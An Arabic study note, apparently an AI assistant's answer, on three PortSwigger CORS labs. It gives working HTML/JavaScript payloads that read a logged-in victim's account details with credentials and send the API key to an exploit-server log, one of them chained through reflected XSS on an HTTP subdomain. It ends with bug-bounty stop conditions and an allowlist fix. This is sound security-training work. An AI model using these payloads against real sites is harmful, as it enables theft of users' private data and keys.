سأقدم لك ملاحظة منظمة عن مختبرات CORS في PortSwigger (3 مختبرات رئيسية)، مع التركيز على **جوهر كل مختبر، وكيفية التلاعب بترويسة `Origin`، والحمولة النموذجية (payload) ووظيفتها**، حتى تتمكن من مراجعتها بسرعة وفهم المنطق وراء كل حل.

### 📝 ملاحظاتك الكاملة عن مختبرات CORS في PortSwigger

**1. CORS vulnerability with basic origin reflection (انعكاس الأصل الأساسي)**
*   **الجوهر**: الخادم يثق بأي أصل (Origin) يصل إليه، ويعيده في ترويسة `Access-Control-Allow-Origin` مع `Access-Control-Allow-Credentials: true`. هذا يعني أن أي موقع يمكنه قراءة بيانات المستخدم المصادق عليه.
*   **كيفية التلاعب بـ `Origin`**: أرسل الطلب إلى Burp Repeater، وأضف ترويسة `Origin: https://example.com` (أي نطاق تريده). لاحظ أن الخادم يعيد نفس القيمة في `Access-Control-Allow-Origin`.
*   **الحمولة (Payload)**:
    ```html
    <script>
      var req = new XMLHttpRequest();
      req.onload = reqListener;
      req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
      req.withCredentials = true;
      req.send();
      function reqListener() {
        location='/log?key='+this.responseText;
      };
    </script>
    ```
*   **ماذا تفعل**: ينشئ `XMLHttpRequest` إلى نقطة النهاية الحساسة (`/accountDetails`) مع `withCredentials = true` (لإرسال كوكي الجلسة). لأن الخادم يثق بأصل صفحة المهاجم (الذي يستضيف هذا السكريبت)، فإن المتصفح يسمح بقراءة الاستجابة. يتم إرسال مفتاح API المسروق إلى سجل خادم الاستغلال عبر `location='/log?key='+...`.

**2. CORS vulnerability with trusted null origin (الثقة في الأصل "null")**
*   **الجوهر**: الخادم يثق بشكل خاص بالأصل `null`. هذا الأصل يظهر في حالات معينة، مثل عندما يكون الطلب قادمًا من `iframe` معزول (sandboxed) أو من ملف محلي. يمكن للمهاجم إنشاء `iframe` بـ `sandbox` لجعل المتصفح يرسل `Origin: null`.
*   **كيفية التلاعب بـ `Origin`**: استخدم `iframe` مع سمة `sandbox="allow-scripts allow-top-navigation allow-forms"` و `srcdoc` لوضع السكريبت بداخله. المتصفح سيرسل تلقائيًا `Origin: null` للطلبات الصادرة من هذا الـ `iframe`.
*   **الحمولة (Payload)**:
    ```html
    <iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="
      <script>
        var req = new XMLHttpRequest();
        req.onload = reqListener;
        req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
        req.withCredentials = true;
        req.send();
        function reqListener() {
          location='https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?key='+encodeURIComponent(this.responseText);
        };
      </script>
    "></iframe>
    ```
*   **ماذا تفعل**: الـ `iframe` المعزول يجعل المتصفح يرسل `Origin: null`. الخادم الذي يثق بهذا الأصل يسمح بقراءة الاستجابة. السكريبت يرسل مفتاح API إلى خادم الاستغلال (مع `encodeURIComponent` لتشفير الاستجابة بشكل صحيح).

**3. CORS vulnerability with trusted insecure protocols (الثقة بالبروتوكولات غير الآمنة)**
*   **الجوهر**: الخادم يثق بجميع النطاقات الفرعية (subdomains) **بغض النظر عن البروتوكول**. هذا يعني أنه يثق بـ `http://stock.YOUR-LAB-ID.web-security-academy.net` حتى لو كان الموقع الرئيسي يستخدم HTTPS. إذا كان هناك ثغرة XSS في النطاق الفرعي غير المشفر (HTTP)، يمكن للمهاجم استغلالها لتنفيذ طلبات CORS.
*   **كيفية التلاعب بـ `Origin`**: استخدم `Origin: http://subdomain.lab-id` (وليس `https://`). الخادم سيعكس هذا الأصل، مما يؤكد أنه يثق بالنطاقات الفرعية غير المشفرة.
*   **الحمولة (Payload)**:
    ```html
    <script>
      document.location="http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true); req.withCredentials = true;req.send();function reqListener() {location='https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?key='%2bthis.responseText; };%3c/script>&storeId=1"
    </script>
    ```
*   **ماذا تفعل**: يتم توجيه الضحية إلى النطاق الفرعي غير المشفر (`http://stock...`) الذي يحتوي على ثغرة XSS في `productId`. السكريبت المحقون هناك ينفذ طلب CORS إلى الموقع الرئيسي (HTTPS). لأن الخادم يثق بالنطاق الفرعي غير المشفر، فإنه يسمح بقراءة الاستجابة، ويتم إرسال مفتاح API إلى خادم الاستغلال.

### 💡 ملخص سريع للتلاعب بـ `Origin`

| المختبر | قيمة `Origin` التي يجب استخدامها | آلية التلاعب |
| :--- | :--- | :--- |
| **Basic origin reflection** | أي قيمة (مثل `https://example.com`) | إضافة ترويسة `Origin` يدويًا في الطلب |
| **Trusted null origin** | `null` | استخدام `iframe` مع `sandbox` و `srcdoc` |
| **Trusted insecure protocols** | `http://subdomain.lab-id` | استخدام نطاق فرعي غير مشفر (HTTP) |

**تذكير أساسي**: عند المراجعة، تذكر أن جوهر CORS ليس "اختراق" الخادم، بل **إقناع المتصفح بأن يسمح لصفحة المهاجم بقراءة استجابة الخادم**. التلاعب بـ `Origin` هو مجرد وسيلة لجعل الخادم يظن أن الطلب قادم من مصدر موثوق.

---

## ✅ حد التوقف وإثبات الضرر للتقرير (Safe PoC & When to Stop)

* **متى تتوقف فوراً (Stop Condition):**
  * توقف بمجرد إثبات أن متصفح حسابك الاختباري قادر على قراءة **استجابة خاصة بك تحتوي على بيانات حساسة** من أصل غير موثوق.
  * **لا** تستخرج بيانات أي مستخدم آخر، ولا تُضاعف الطلبات.
* **أقل دليل مطلوب لقبول التقرير (Minimal Proof for Triage):**
  * طلب HTTP مع ترويسة `Origin` اختبارية، والاستجابة التي تُظهر `Access-Control-Allow-Origin` مع `Access-Control-Allow-Credentials: true`.
  * دليل (لقطة شاشة أو مخرجات Network) يثبت أن الاستجابة تتضمن فعلياً بيانات حساسة لحسابك الاختباري وليست بيانات عامة.
  * توضيح أن الثغرة قابلة للقراءة عبر المتصفح فقط في حال نجاح إرسال الكوكيز (`SameSite`).
* **ملاحظة لإغلاق التقرير (Impact & Fix):**
  * اقترح قائمة سماح صارمة ودقيقة (Exact allowlist) للنطاقات الموثوقة دون عكس `Origin` أو الوثوق بـ `null` أو بروتوكولات غير مشفرة.
